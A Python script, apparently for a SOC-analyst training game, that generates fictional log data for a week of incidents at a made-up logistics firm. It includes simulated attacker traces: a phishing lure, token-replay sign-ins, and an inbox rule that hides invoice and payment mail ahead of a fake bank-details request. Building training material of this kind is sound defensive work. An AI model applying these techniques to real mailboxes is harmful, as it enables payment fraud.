#!/usr/bin/env python3
"""Builds the campaign: data/campaign.json and one shift file per playable night.

One seeded World (company, staff, devices, sign-ins, email, URL clicks, mailbox audit
logs, travel requests, the IT change calendar) covers the whole week. Each night's file
holds the rows logged before that night's shift ends (the game hides rows newer than the
shift clock), plus that night's incidents, mail, Morgan's lines and Dev's dialogue.

Incidents, mail, queue items and lines can depend on flags carried over from earlier
nights: "if": flag (only with it) or "unless": flag (only without it); either can take a
list, and "if_any" takes a list. Incidents set
flags through "carry" rules evaluated when they are closed.

  Night 1  Thu 10 Dec  ALR-10442  Lena Marsh signs in from Lisbon        Benign Positive
                       ALR-10443  Dev Chauhan "in Iceland"               False Positive
  Night 2  Fri 11 Dec  ALR-10469  Tom Bryce's old phone (Low)            Benign Positive
                       ALR-10471  Aisha Karim's inbox rule (High)        True Positive
                       ALR-10473  Owen Pryce grants mailbox access (Low) Benign Positive
                       ALR-10474  Nadia Ferreira "in Iceland"            False Positive
                                  (only if the rule was not tuned on night 1)
  Night 3  Sat 12 Dec  ALR-10488  "Ransomware" on the file server (High) Benign Positive
                                  (Owen's approved archive job)
                       ALR-10491  PowerShell on Jon Hale's laptop        True Positive
                                  (a macro in a fake conference agenda)
  Night 4  Sun 13 Dec  ALR-10502  New admin account on WP-DB01 (Medium)  Benign Positive
                                  (the vendor's upgrade runbook, CHG-2201)
                       ALR-10505  Tom's failed sign-ins, again (Low)    True Positive
                                  (a password spray; Clara Voss's account opens)
                       ALR-10506  Macro attachment for Lena (Low)       True Positive
                                  (only if the summit domain was never blocked)
                       ALR-10508  Jon's stolen session used (Medium)    True Positive
                                  (only if Jon's sessions were never revoked)
                       Morgan is off sick: no hints; escalations go to Ravi. Ellie rings the
                       desk phone about a caller who wanted the server room door code.
  Night 5  Mon 14 Dec  ALR-10529  The server room door                   True Positive
                                  (Low if the code was changed after Ellie's call: the
                                  door holds; Medium if not: it opens, a device is planted)
                       ALR-10531  Sign-in secrets read on Owen's laptop  True Positive
                                  (High: a fake Kestrel hotfix. Its "stages" are the
                                  attacker's next steps, stopped by isolating in time;
                                  the last one, encryption at 04:25, is a breach)
                       ALR-10534  USB on the warehouse kiosk (Medium)    Benign Positive
                       Morgan is back. The week ends with the case file (three questions);
                       clues for the case board come from tasks across the week (CLUES).

Rows can carry "_when" (a condition: only in that version of the night) and "_stage"
("ALR-x:stage": only once that attacker step has happened).

Seeded, so the output is identical on every run; CI checks the committed files match.
All people, companies and domains are fictional (.example). IP addresses come from the
RFC 5737 documentation ranges. MITRE ATT&CK IDs and names were checked against attack.mitre.org
in December 2026.
"""
import base64
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

SEED = 1001
DOMAIN = "haldenrowe.example"
ROOT = Path(__file__).resolve().parent.parent
OUT_DIR = ROOT / "data" / "shifts"
CAMPAIGN = ROOT / "data" / "campaign.json"
FORMAT_VERSION = 5

APPS = ["Outlook", "Teams", "SharePoint", "Warehouse Portal"]
D8 = datetime(2026, 12, 8, tzinfo=timezone.utc)
D9 = D8 + timedelta(days=1)
D10 = D8 + timedelta(days=2)
D11 = D8 + timedelta(days=3)
D12 = D8 + timedelta(days=4)
D13 = D8 + timedelta(days=5)
D14 = D8 + timedelta(days=6)
# Endpoint events reach the SIEM from Friday lunchtime (IT's mail m-17).
EDR_START = D11 + timedelta(hours=12)

# The office's internet line changes at 03:00 on 10 December (change CHG-2196). The old
# address is a trusted network (no MFA prompt); the new one is not trusted yet, and the
# location database wrongly places it in Iceland.
OFFICE_IP = "203.0.113.10"
NEW_OFFICE_IP = "203.0.113.80"
LINE_SWITCH = D10 + timedelta(hours=3)
LINE_BACK = D10 + timedelta(hours=3, minutes=15)

# (short name, display name, role, works nights)
STAFF = [
    ("lena.marsh", "Lena Marsh", "Key Account Manager", False),
    ("tom.bryce", "Tom Bryce", "Fleet Coordinator", False),
    ("aisha.karim", "Aisha Karim", "Finance Analyst", False),
    ("owen.pryce", "Owen Pryce", "IT Administrator", False),
    ("mei.tanaka", "Mei Tanaka", "Procurement Lead", False),
    ("sam.okoro", "Sam Okoro", "HR Partner", False),
    ("ravi.menon", "Ravi Menon", "Operations Manager", False),
    ("clara.voss", "Clara Voss", "Customer Service", False),
    ("jon.hale", "Jon Hale", "Sales Executive", False),
    ("nadia.ferreira", "Nadia Ferreira", "Planner", False),
    ("dev.chauhan", "Dev Chauhan", "Night Warehouse Supervisor", True),
    ("ellie.ward", "Ellie Ward", "Night Dispatch Clerk", True),
]
DAY_STAFF = [s for s, _n, _r, night in STAFF if not night]

PHISH_SENDER = "billing@northgate-freight-invoices.example"
PHISH_URL = "https://northgate-freight-invoices.example/view/88213"
PHISH_SUBJECT = "Overdue invoice INV-88213 - payment required"
REAL_SUPPLIER = "accounts@northgatefreight.example"
ATTACKER_IP = "198.51.100.150"
LISBON_IP = "192.0.2.44"
TOM_PHONE_IP = "198.51.100.200"
C2_IP = "198.51.100.77"
LURE_SENDER = "agenda@dublin-logistics-summit.example"
LURE_FILE = "Speaker_Agenda_DLS.docm"
ARCHIVE_EXE = "ArchiveAgent.exe"
# Night 4: a password spray from a hosting provider, a mailbox for stolen mail, and the
# Warehouse Portal vendor working remotely.
SPRAY_IPS = ["192.0.2.161", "192.0.2.162", "192.0.2.163", "192.0.2.164"]
SPRAY_TARGETS = ["lena.marsh", "tom.bryce", "aisha.karim", "owen.pryce", "mei.tanaka", "sam.okoro", "ravi.menon",
                 "clara.voss", "jon.hale", "nadia.ferreira"]
DROP_DOMAIN = "mailvault-drop.example"
KESTREL_IP = "198.51.100.40"
LURE2_FILE = "Speaker_Travel_DLS.docm"
JON_TOKEN = {"if_any": ["jon_token_live", "jon_compromise_missed"]}  # Jon's stolen session still works.
# Night 5: a fake vendor support domain and its "hotfix", and where the stolen files go.
HOTFIX_DOMAIN = "kestrel-systems-support.example"
HOTFIX_SENDER = f"support@{HOTFIX_DOMAIN}"
HOTFIX_FILE = "KestrelHotfix_7402.exe"
OWEN_LAPTOP = "LAPTOP-OP04"
EXFIL_IP = "198.51.100.88"
DOOR_HELD = {"if": "door_code_reported"}  # The server room code was changed on Sunday.
DOOR_OPEN = {"unless": "door_code_reported"}
ARCHIVE_DIR = "C:\\Program Files\\Halden Archive\\"
OFFICE_DIR = "C:\\Program Files\\Microsoft Office\\root\\Office16\\"
SYS32 = "C:\\Windows\\System32\\"
PS_DIR = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\"
# Some everyday emails carry an attachment (chosen by subject, so no extra randomness).
ATTACHMENTS = {"Weekly route plan": "route_plan_wk50.xlsx", "Minutes: ops stand-up": "standup_minutes.docx",
               "Quarter-end checklist": "QE_checklist.xlsx", "Re: customs paperwork": "customs_forms.pdf"}

# Night shift: clock starts at 02:31 and the day shift takes over at 08:30.
NIGHTS = [
    {"id": "night1", "number": 1, "date": "Thu 10 Dec", "day": D10, "title": "Orientation",
     "teaser": "Your first night. Two alerts from the same detection rule: find out what really happened behind each one."},
    {"id": "night2", "number": 2, "date": "Fri 11 Dec", "day": D11, "title": "Quarter-end",
     "teaser": "New tonight: a High-severity incident, and Low alerts competing for your time."},
    {"id": "night3", "number": 3, "date": "Sat 12 Dec", "day": D12, "title": "Crying wolf",
     "teaser": "New tonight: endpoint logs from laptops and servers, and alerts that land on top of each other."},
    {"id": "night4", "number": 4, "date": "Sun 13 Dec", "day": D13, "title": "Alone",
     "teaser": "Morgan is off sick: no hints, and only the on-call manager to escalate to. The desk phone rings too."},
    {"id": "night5", "number": 5, "date": "Mon 14 Dec", "day": D14, "title": "The big one",
     "teaser": "The last night of the rota. Everything from this week comes back, and this time the attacker won't wait for you."},
]
LATER_NIGHTS = []
# Focus at the start of each night: you've been up since the afternoon, and day sleep
# never quite makes up for it, so the week wears on you.
START_FOCUS = [90, 85, 80, 80, 75]

SUSPICIOUS_SIGNIN_PLAYBOOK = {"name": "Suspicious sign-in triage", "steps": [
    {"id": "pb1", "text": "Find the raw sign-in event behind the alert."},
    {"id": "pb2", "text": "Compare it with the user's normal sign-in pattern."},
    {"id": "pb3", "text": "Check whether the device is known and trusted."},
    {"id": "pb4", "text": "Look for a legitimate reason for the activity."},
    {"id": "pb5", "text": "Look for signs of password guessing or attacker follow-up."},
    {"id": "pb6", "text": "Decide on a proportionate response."}]}
CHANGE_PLAYBOOK = {"name": "Privileged change triage", "steps": [
    {"id": "pb1", "text": "Find exactly what was changed, and by which account."},
    {"id": "pb2", "text": "Check that the account was used by its owner (device, location, MFA)."},
    {"id": "pb3", "text": "Check whether the change was requested and approved."},
    {"id": "pb4", "text": "Decide on a proportionate response."}]}
MEDIUM_SLA = {"name": "Medium severity", "acknowledge_minutes": 30, "resolve_minutes": 120}
HIGH_SLA = {"name": "High severity", "acknowledge_minutes": 15, "resolve_minutes": 60}
LOW_SLA = {"name": "Low severity", "acknowledge_minutes": 60, "resolve_minutes": 240}
CONTAINMENT = ["reset_password", "revoke_sessions", "disable_account"]


def upn(short):
    return f"{short}@{DOMAIN}"


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def office_net(dt):
    """(ip, city, country) of the office's internet line at time dt."""
    if dt < LINE_SWITCH:
        return OFFICE_IP, "Manchester", "GB"
    return NEW_OFFICE_IP, "Reykjavik", "IS"


class World:
    """Collects table rows. A row may carry a '_tag' so stories can find its id later."""

    def __init__(self, rng):
        self.rng = rng
        self.tables = {}
        self.home_ip = {s: f"198.51.100.{20 + i}" for i, (s, *_r) in enumerate(STAFF)}
        self.device_of = {}
        self.kiosk = None

    def add(self, table, row, tag=None, when=None):
        if tag:
            row["_tag"] = tag
        if when:
            row["_when"] = when  # Only in weeks where earlier nights went this way (see CaseSession).
        self.tables.setdefault(table, []).append(row)
        return row

    def signin(self, dt, short, app, ip, city, country, result=0, mfa=None, device=None, tag=None, when=None):
        dev_name, dev_id = device if device is not None else self.device_of[short]
        if mfa is None:
            mfa = "Not required (trusted office network)" if ip == OFFICE_IP else "MFA completed (Authenticator app)"
        return self.add("SigninLogs", {
            "TimeGenerated": iso(dt), "UserPrincipalName": upn(short), "AppDisplayName": app,
            "IPAddress": ip, "City": city, "Country": country, "DeviceName": dev_name, "DeviceId": dev_id,
            "ResultType": result,
            "ResultDescription": "Success" if result == 0 else "Invalid username or password",
            "MfaDetail": mfa if result == 0 else "Not reached",
        }, tag, when)

    def office_signin(self, dt, short, app, device=None, tag=None):
        ip, city, country = office_net(dt)
        return self.signin(dt, short, app, ip, city, country, device=device, tag=tag)

    def email(self, dt, sender, recipient, subject, action="Delivered", urls=0, attachment="", tag=None, when=None):
        return self.add("EmailEvents", {
            "TimeGenerated": iso(dt), "SenderAddress": sender, "RecipientAddress": recipient,
            "Subject": subject, "DeliveryAction": action, "UrlCount": urls, "AttachmentName": attachment,
        }, tag, when)

    def device(self, dt, device, action, account, file, folder="", cmd="", parent="", remote="", details="", tag=None,
               when=None, stage=None):
        row = self.add("DeviceEvents", {
            "TimeGenerated": iso(dt), "DeviceName": device, "ActionType": action, "AccountName": account,
            "FileName": file, "FolderPath": folder, "CommandLine": cmd, "InitiatingProcess": parent,
            "RemoteIP": remote, "Details": details,
        }, tag, when)
        if stage:
            row["_stage"] = stage  # Only in the logs if the attacker gets that far (CaseSession stages).
        return row

    def door(self, dt, door, method, credential, result, tag=None, when=None):
        return self.add("DoorAccessLogs", {
            "TimeGenerated": iso(dt), "Door": door, "Method": method, "Credential": credential, "Result": result,
        }, tag, when)

    def click(self, dt, short, url, action, tag=None):
        return self.add("UrlClickEvents", {
            "TimeGenerated": iso(dt), "AccountUpn": upn(short), "Url": url, "ActionType": action,
        }, tag)

    def audit(self, dt, short, operation, ip, details, tag=None, when=None):
        return self.add("MailboxAuditLogs", {
            "TimeGenerated": iso(dt), "UserId": upn(short), "Operation": operation,
            "ClientIP": ip, "Details": details,
        }, tag, when)

    def finish(self):
        """Sorts rows by time, assigns ids and returns (tables, tag -> [ids])."""
        prefixes = {"SigninLogs": "si", "Devices": "dv", "TravelRequests": "tr", "EmailEvents": "em",
                    "UrlClickEvents": "uc", "MailboxAuditLogs": "au", "ChangeRequests": "ch", "DeviceEvents": "de",
                    "DoorAccessLogs": "da"}
        tags = {}
        for name, rows in self.tables.items():
            if rows and "TimeGenerated" in rows[0]:
                rows.sort(key=lambda r: r["TimeGenerated"])
            for i, row in enumerate(rows):
                row["_id"] = f"{prefixes[name]}-{i + 1:03d}"
                tag = row.pop("_tag", None)
                if tag:
                    tags.setdefault(tag, []).append(row["_id"])
        return self.tables, tags


def in_window(dt, windows):
    return any(a <= dt < b for a, b in windows)


def build_world(rng):
    w = World(rng)
    # Devices.
    tags = {"jon.hale": "jon_device", "lena.marsh": "lena_device", "owen.pryce": "owen_device"}
    for idx, (short, *_r) in enumerate(STAFF):
        initials = "".join(p[0] for p in short.split(".")).upper()
        name = f"LAPTOP-{initials}{idx + 1:02d}"
        dev_id = f"dvc-{rng.getrandbits(32):08x}"
        w.device_of[short] = (name, dev_id)
        w.add("Devices", {"DeviceId": dev_id, "DeviceName": name, "Owner": upn(short),
                          "OS": rng.choice(["Windows 11 23H2", "Windows 11 24H2"]),
                          "Compliant": short != "jon.hale",  # Jon missed an update; unrelated.
                          "EnrolledOn": f"2025-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d}"},
              tag=tags.get(short))
    kiosk_id = f"dvc-{rng.getrandbits(32):08x}"
    w.kiosk = ("KIOSK-WH01", kiosk_id)
    w.add("Devices", {"DeviceId": kiosk_id, "DeviceName": "KIOSK-WH01", "Owner": upn("dev.chauhan"),
                      "OS": "Windows 11 IoT", "Compliant": True, "EnrolledOn": "2024-03-02"}, tag="kiosk_device")
    w.add("Devices", {"DeviceId": "dvc-5e1f0a01", "DeviceName": "FS-01", "Owner": upn("owen.pryce"),
                      "OS": "Windows Server 2022", "Compliant": True, "EnrolledOn": "2023-09-18"}, tag="fs01_device")

    # Daytime sign-ins, 8-10 December. On the 10th Lena is at the expo in Lisbon and
    # Nadia has a day off; everyone in the office is on the new internet line.
    for day in range(3):
        base = D8 + timedelta(days=day)
        for short in DAY_STAFF:
            if short == "nadia.ferreira" and day == 2:
                continue
            latest = 12.0 if (short == "lena.marsh" and day == 1) else 18.5  # Lena leaves for her flight.
            for _ in range(rng.randint(3, 6)):
                t = base + timedelta(hours=rng.uniform(7.5, latest))
                app = rng.choice(APPS)
                if short == "lena.marsh" and day == 2:
                    w.signin(t, short, app, LISBON_IP, "Lisbon", "PT", tag="lena_lisbon_day")
                    continue
                tag = {"lena.marsh": "lena_gb", "tom.bryce": "tom_normal"}.get(short)
                if rng.random() < 0.7:
                    w.office_signin(t, short, app, tag=tag)
                else:
                    w.signin(t, short, app, w.home_ip[short], "Manchester", "GB", tag=tag)

    # Night staff sign in late; that is normal for them. The stories below add the rows
    # around the internet line switch, so random ones keep clear of it.
    quiet = [(D10 + timedelta(hours=2, minutes=40), D10 + timedelta(hours=3, minutes=35)),
             (D11 + timedelta(hours=3, minutes=45), D11 + timedelta(hours=4, minutes=40))]
    for start in [D8 + timedelta(hours=21), D9 + timedelta(hours=21), D10 + timedelta(hours=21)]:
        for short in ["dev.chauhan", "ellie.ward"]:
            for _ in range(rng.randint(4, 6)):
                t = start + timedelta(hours=rng.uniform(0, 8.0))
                if in_window(t, quiet):
                    continue
                device = w.kiosk if (short == "dev.chauhan" and rng.random() < 0.5) else None
                app = rng.choice(["Warehouse Portal", "Teams", "Outlook"])
                w.office_signin(t, short, app, device=device, tag="newip_night" if t >= LINE_SWITCH else None)

    # Known noise: Tom's old phone retrying an expired password through a VPN exit.
    t = D9 + timedelta(hours=22, minutes=3)
    while t < D11 + timedelta(hours=6):
        w.signin(t, "tom.bryce", "Exchange ActiveSync", TOM_PHONE_IP, "Amsterdam", "NL",
                 result=50126, device=("(unregistered)", ""), tag="tom_noise")
        t += timedelta(minutes=30, seconds=rng.randint(-40, 40))

    # Ordinary email traffic and clicks.
    externals = ["news@logistics-weekly.example", "noreply@payroll-portal.example",
                 "orders@harbourline.example", REAL_SUPPLIER, "events@freight-forum.example"]
    subjects = ["Weekly route plan", "Re: delivery slot change", "Payroll reminder", "Customer escalation",
                "Minutes: ops stand-up", "Re: pallet count", "Quarter-end checklist", "Fleet maintenance window",
                "Re: customs paperwork", "Lunch & learn: Excel tips"]
    for day in range(3):
        base = D8 + timedelta(days=day)
        for _ in range(22):
            t = base + timedelta(hours=rng.uniform(7.0, 18.0))
            if rng.random() < 0.6:
                sender = upn(rng.choice(DAY_STAFF))
            else:
                sender = rng.choice(externals[:3] + externals[4:])
            recipient = upn(rng.choice(DAY_STAFF))
            subject = rng.choice(subjects)
            urls = rng.choice([0, 0, 1, 2])
            w.email(t, sender, recipient, subject, urls=urls, attachment=ATTACHMENTS.get(subject, ""))
    for _ in range(14):
        t = D8 + timedelta(hours=rng.uniform(8, 66))
        w.click(t, rng.choice(DAY_STAFF), rng.choice([
            "https://intranet.haldenrowe.example/routes", "https://www.logistics-weekly.example/issue/412",
            "https://payroll-portal.example/payslips", "https://harbourline.example/track"]), "ClickAllowed")

    # Ordinary mailbox changes (one of them is a harmless inbox rule).
    w.audit(D8 + timedelta(hours=11, minutes=20), "clara.voss", "New-InboxRule", OFFICE_IP,
            "Name: 'Newsletters'; FromAddressContainsWords: news@; MoveToFolder: Newsletters", tag="clara_rule")
    w.audit(D8 + timedelta(hours=14, minutes=5), "owen.pryce", "Add-MailboxPermission", OFFICE_IP,
            "Grant FullAccess on shared mailbox dispatch@ to ellie.ward", tag="owen_old_grant")
    w.audit(D9 + timedelta(hours=15, minutes=58), "lena.marsh", "Set-MailboxAutoReplyConfiguration",
            w.home_ip["lena.marsh"],
            "AutoReplyState: Enabled; Message: 'I'm at the Lisbon Logistics Expo until 12 Dec. Jon Hale is covering.'",
            tag="lena_autoreply")

    # Travel requests.
    for req, who, dest, dep, ret, status, by in [
            ("TR-2291", "ravi.menon", "Rotterdam, NL", "2026-11-17", "2026-11-19", "Completed", "mei.tanaka"),
            ("TR-2304", "lena.marsh", "Lisbon, PT", "2026-12-09", "2026-12-12", "Approved", "ravi.menon"),
            ("TR-2307", "jon.hale", "Dublin, IE", "2026-12-15", "2026-12-16", "Pending", ""),
            ("TR-2310", "nadia.ferreira", "Porto, PT", "2027-01-11", "2027-01-14", "Approved", "ravi.menon")]:
        w.add("TravelRequests", {"RequestId": req,
                                 "Employee": upn(who), "Destination": dest, "DepartDate": dep, "ReturnDate": ret,
                                 "Status": status, "ApprovedBy": upn(by) if by else ""},
              tag="lena_travel" if who == "lena.marsh" else None)
    build_friday(w, rng)
    build_weekend(w)
    build_monday(w)
    return w


def build_friday(w, rng):
    """Friday 11 December and the night into Saturday. Generated after everything else, so
    the earlier days stay exactly as they were."""
    subjects = ["Weekly route plan", "Re: delivery slot change", "Customer escalation", "Re: pallet count",
                "Quarter-end checklist", "Re: customs paperwork", "Friday drinks?", "Minutes: ops stand-up"]
    for short in DAY_STAFF:
        for _ in range(rng.randint(3, 6)):
            t = D11 + timedelta(hours=rng.uniform(7.5, 17.5))
            app = rng.choice(APPS)
            if short == "lena.marsh":  # the last day of the expo
                w.signin(t, short, app, LISBON_IP, "Lisbon", "PT", tag="lena_lisbon_day")
            elif rng.random() < 0.7:
                w.office_signin(t, short, app, tag="tom_normal" if short == "tom.bryce" else None)
            else:
                w.signin(t, short, app, w.home_ip[short], "Manchester", "GB",
                         tag="tom_normal" if short == "tom.bryce" else None)
    for short in ["dev.chauhan", "ellie.ward"]:
        for _ in range(rng.randint(4, 6)):
            t = D11 + timedelta(hours=21 + rng.uniform(0, 8.0))
            device = w.kiosk if (short == "dev.chauhan" and rng.random() < 0.5) else None
            w.office_signin(t, short, rng.choice(["Warehouse Portal", "Teams", "Outlook"]), device=device,
                            tag="newip_night")
    for _ in range(20):
        t = D11 + timedelta(hours=rng.uniform(7.0, 17.0))
        subject = rng.choice(subjects)
        w.email(t, upn(rng.choice(DAY_STAFF)), upn(rng.choice(DAY_STAFF)), subject, urls=rng.choice([0, 1]),
                attachment=ATTACHMENTS.get(subject, ""))
    for _ in range(4):
        w.click(D11 + timedelta(hours=rng.uniform(8, 17)), rng.choice(DAY_STAFF),
                rng.choice(["https://intranet.haldenrowe.example/routes", "https://harbourline.example/track"]),
                "ClickAllowed")


def build_weekend(w):
    """Saturday 12 December and the night into Sunday, for night 4. Its own random stream and
    only times after night 3's shift ended, so nothing earlier moves."""
    rng = random.Random(SEED + 4)
    sat = D12
    for short in ["ravi.menon", "mei.tanaka", "owen.pryce", "aisha.karim", "nadia.ferreira", "sam.okoro"]:
        for _ in range(rng.randint(1, 3)):
            t = sat + timedelta(hours=rng.uniform(9.0, 19.0))
            w.signin(t, short, rng.choice(["Outlook", "Teams"]), w.home_ip[short], "Manchester", "GB")
    # Lena flies home from Lisbon; Jon and Clara read their mail at home.
    w.signin(sat + timedelta(hours=9, minutes=10, seconds=4), "lena.marsh", "Outlook", LISBON_IP, "Lisbon", "PT")
    w.signin(sat + timedelta(hours=19, minutes=36, seconds=40), "lena.marsh", "Outlook", w.home_ip["lena.marsh"],
             "Manchester", "GB", tag="lena_home")
    w.signin(sat + timedelta(hours=12, minutes=9, seconds=12), "jon.hale", "Outlook", w.home_ip["jon.hale"],
             "Manchester", "GB", tag="jon_weekend")
    w.signin(sat + timedelta(hours=10, minutes=41, seconds=3), "clara.voss", "Outlook", w.home_ip["clara.voss"],
             "Manchester", "GB", tag="clara_home")
    # The warehouse night shift. The portal is down from 02:00 to 04:00, so no portal sign-ins then.
    for short in ["dev.chauhan", "ellie.ward"]:
        for _ in range(rng.randint(4, 6)):
            t = sat + timedelta(hours=21 + rng.uniform(0, 8.0))
            app = rng.choice(["Teams", "Outlook", "Warehouse Portal"])
            if app == "Warehouse Portal" and D13 + timedelta(hours=2) <= t < D13 + timedelta(hours=4):
                app = "Teams"
            device = w.kiosk if (short == "dev.chauhan" and app == "Warehouse Portal") else None
            w.office_signin(t, short, app, device=device)
    for _ in range(8):
        t = sat + timedelta(hours=rng.uniform(9.0, 20.0))
        sender = rng.choice(["news@logistics-weekly.example", "noreply@payroll-portal.example",
                             "orders@harbourline.example", upn(rng.choice(DAY_STAFF))])
        w.email(t, sender, upn(rng.choice(DAY_STAFF)), rng.choice(["Weekend rota", "Re: delivery slot change",
                                                                   "Your weekly digest", "Customer escalation"]))
    for short in ["ravi.menon", "mei.tanaka", "lena.marsh"]:
        laptop = w.device_of[short][0]
        w.device(sat + timedelta(hours=rng.uniform(10.0, 18.0)), laptop, "ProcessCreated", short, "OUTLOOK.EXE",
                 OFFICE_DIR, cmd='"OUTLOOK.EXE"', parent="explorer.exe")
    for h in [21.3, 23.8, 25.2]:
        w.device(sat + timedelta(hours=h, seconds=rng.randint(0, 59)), "KIOSK-WH01", "ProcessCreated", "dev.chauhan",
                 "wpclient.exe", "C:\\Program Files\\Warehouse Portal\\", cmd='"wpclient.exe" --kiosk', parent="explorer.exe")
    w.device(D13 + timedelta(hours=1, seconds=3), "FS-01", "ProcessCreated", "svc-backup", "BackupAgent.exe",
             "C:\\Program Files\\Halden Backup\\", cmd='"BackupAgent.exe" --nightly --target \\\\BK-01\\fs01',
             parent="svchost.exe", details="Started by the Task Scheduler (task 'Nightly backup')", tag="backup_sun")
    # The Warehouse Portal's two servers, which the vendor looks after.
    w.add("Devices", {"DeviceId": "dvc-5e1f0a02", "DeviceName": "WP-APP01", "Owner": "warehouse.systems@" + DOMAIN,
                      "OS": "Windows Server 2022", "Compliant": True, "EnrolledOn": "2024-02-12"})
    w.add("Devices", {"DeviceId": "dvc-5e1f0a03", "DeviceName": "WP-DB01", "Owner": "warehouse.systems@" + DOMAIN,
                      "OS": "Windows Server 2022", "Compliant": True, "EnrolledOn": "2024-02-12"}, tag="wpdb_device")


# The IT change calendar. Status depends on the night it is read.
CHANGES = [
    ("CHG-2188", "Patch the Warehouse Portal servers", "owen.pryce", "2026-12-06T22:00:00Z", "2026-12-06T23:30:00Z",
     "Monthly security updates.", None),
    ("CHG-2196", "Move the Manchester office to the new internet line", "owen.pryce", "2026-12-10T03:00:00Z",
     "2026-12-10T03:15:00Z",
     f"Second provider's line goes live. The office's public address changes from {OFFICE_IP} to {NEW_OFFICE_IP}. "
     "Expect a short outage.", "chg_2196"),
    ("CHG-2201", "Warehouse Portal maintenance", "warehouse.systems", "2026-12-13T02:00:00Z", "2026-12-13T04:00:00Z",
     "Kestrel Systems upgrades the Warehouse Portal to 7.4 remotely, through the vendor access gateway (account "
     "v-kestrel). Their runbook creates a temporary local admin account, kestrel_tmp, on WP-DB01 for the upgrade and "
     "deletes it afterwards. Night shift uses the paper fallback.", "chg_2201"),
    ("CHG-2207", "Give night dispatch access to the nightdesk@ shared mailbox", "owen.pryce", "2026-12-11T03:30:00Z",
     "2026-12-11T04:30:00Z",
     "Requested by Ellie Ward for the new night dispatch rota. Done remotely by the IT on-call admin.", "chg_2207"),
    ("CHG-2210", "Replace the dispatch printer", "facilities", "2026-12-15T09:00:00Z", "2026-12-15T10:00:00Z",
     "Old printer keeps jamming.", None),
    ("CHG-2212", "Archive the 2024 dispatch records on FS-01", "owen.pryce", "2026-12-12T02:00:00Z",
     "2026-12-12T05:00:00Z",
     "One-off job: the archive agent compresses last year's dispatch files on FS-01 and marks them archived "
     "(.arc). Runs as svc-archive from a scheduled task. The dispatch share may be slow.", "chg_2212"),
]


def change_rows(now):
    rows, tags = [], {}
    for i, (cid, title, owner, start, end, details, tag) in enumerate(CHANGES):
        if end <= now:
            status = "Completed"
        elif cid == "CHG-2210":
            status = "Pending"
        else:
            status = "Approved"
        row = {"ChangeId": cid, "Title": title, "Owner": upn(owner), "WindowStart": start, "WindowEnd": end,
               "Status": status, "Details": details, "_id": f"ch-{i + 1:03d}"}
        rows.append(row)
        if tag:
            tags[tag] = [row["_id"]]
    return rows, tags


# --- Night 1 stories ---------------------------------------------------------------------

def story_lena(w):
    """Lena signs in from Lisbon on her own laptop after one typo. Benign."""
    dev = w.device_of["lena.marsh"]
    w.signin(D9 + timedelta(hours=13, minutes=48), "lena.marsh", "Outlook", w.home_ip["lena.marsh"], "Manchester", "GB", device=dev, tag="lena_gb")
    w.signin(D9 + timedelta(hours=16, minutes=2), "lena.marsh", "Teams", w.home_ip["lena.marsh"], "Manchester", "GB", device=dev, tag="lena_gb")
    w.signin(D10 + timedelta(hours=2, minutes=12, seconds=5), "lena.marsh", "Outlook", LISBON_IP, "Lisbon", "PT", result=50126, device=dev, tag="lena_typo")
    w.signin(D10 + timedelta(hours=2, minutes=14, seconds=37), "lena.marsh", "Outlook", LISBON_IP, "Lisbon", "PT", device=dev, tag="lena_alert")
    w.signin(D10 + timedelta(hours=2, minutes=19, seconds=50), "lena.marsh", "Warehouse Portal", LISBON_IP, "Lisbon", "PT", device=dev, tag="lena_portal")


def story_new_line(w):
    """The office moves to a new internet line at 03:00 and the location database places
    the new address in Iceland. Dev and Ellie never leave the warehouse."""
    at = lambda h, m, s: D10 + timedelta(hours=h, minutes=m, seconds=s)
    w.office_signin(at(2, 47, 12), "dev.chauhan", "Warehouse Portal", device=w.kiosk, tag="dev_before")
    w.office_signin(at(2, 52, 30), "ellie.ward", "Outlook", tag="ellie_before")
    w.office_signin(at(3, 16, 40), "dev.chauhan", "Warehouse Portal", device=w.kiosk, tag="dev_alert")
    w.office_signin(at(3, 18, 5), "ellie.ward", "Outlook", tag="ellie_same_ip")
    w.office_signin(at(3, 24, 51), "dev.chauhan", "Teams", device=w.kiosk, tag="newip_n1")
    w.office_signin(at(3, 29, 14), "ellie.ward", "Warehouse Portal", tag="newip_n1")


# --- Night 2 stories ---------------------------------------------------------------------

def story_aisha(w):
    """Credential phishing through an attacker-in-the-middle page, then token replay at
    night, an inbox rule to hide replies, and a fraudulent payment request."""
    no_device = ("(unregistered)", "")
    # The genuine supplier's invoice the same morning (decoy).
    w.email(D10 + timedelta(hours=10, minutes=12), REAL_SUPPLIER, upn("aisha.karim"),
            "Invoice INV-88190 for November", urls=1, attachment="INV-88190.pdf", tag="real_invoice")
    # The phishing email to three people.
    for short in ["aisha.karim", "mei.tanaka", "sam.okoro"]:
        w.email(D10 + timedelta(hours=17, minutes=31, seconds=8), PHISH_SENDER, upn(short), PHISH_SUBJECT,
                urls=1, tag="phish_aisha" if short == "aisha.karim" else "phish_others")
    w.click(D10 + timedelta(hours=17, minutes=46, seconds=51), "aisha.karim", PHISH_URL, "ClickAllowed", tag="aisha_click")
    w.click(D10 + timedelta(hours=18, minutes=2, seconds=10), "sam.okoro", PHISH_URL, "ClickBlocked", tag="sam_blocked")
    # The fake page relays her login, so the attacker's server signs in and she approves MFA.
    w.signin(D10 + timedelta(hours=17, minutes=47, seconds=30), "aisha.karim", "Outlook", ATTACKER_IP, "Frankfurt", "DE",
             device=no_device, tag="aitm_signin")
    # Overnight the attacker reuses the stolen session token: no password, no MFA prompt.
    for minutes, app in [(51, "Outlook"), (63, "Exchange Online")]:
        w.signin(D11 + timedelta(hours=2, minutes=minutes, seconds=19), "aisha.karim", app, ATTACKER_IP, "Frankfurt", "DE",
                 mfa="MFA requirement satisfied by claim in the token", device=no_device, tag="token_replay")
    w.audit(D11 + timedelta(hours=2, minutes=58, seconds=40), "aisha.karim", "New-InboxRule", ATTACKER_IP,
            "Name: '..'; SubjectOrBodyContainsWords: invoice, payment, bank; MoveToFolder: RSS Feeds; MarkAsRead: True",
            tag="evil_rule")
    w.email(D11 + timedelta(hours=3, minutes=4, seconds=12), upn("aisha.karim"), upn("mei.tanaka"),
            "Re: Northgate Freight - updated bank details", tag="bec_email")


def story_tom(w):
    """The failure that tips Tom's noise over the alert threshold just before handover."""
